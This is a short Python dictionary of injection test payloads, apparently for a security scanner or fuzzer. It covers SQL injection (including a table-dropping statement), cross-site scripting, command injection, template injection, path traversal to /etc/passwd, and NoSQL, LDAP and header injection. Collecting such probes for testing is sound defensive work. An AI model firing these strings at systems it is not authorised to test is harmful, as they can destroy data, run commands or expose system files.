PAYLOADS = {
    "SQLi": ["' OR 1=1--", "'; DROP TABLE users--"],
    "XSS": ["<script>alert(1)</script>"],
    "CMD": [";id", "&& whoami"],
    "SSTI": ["{{7*7}}"],
    "Traversal": ["../../etc/passwd"],
    "NoSQL": ['{"$ne": ""}'],
    "LDAP": ["*)(uid=*))(|(uid=*"],
    "Header": ["test\r\nInjected: yes"]
}
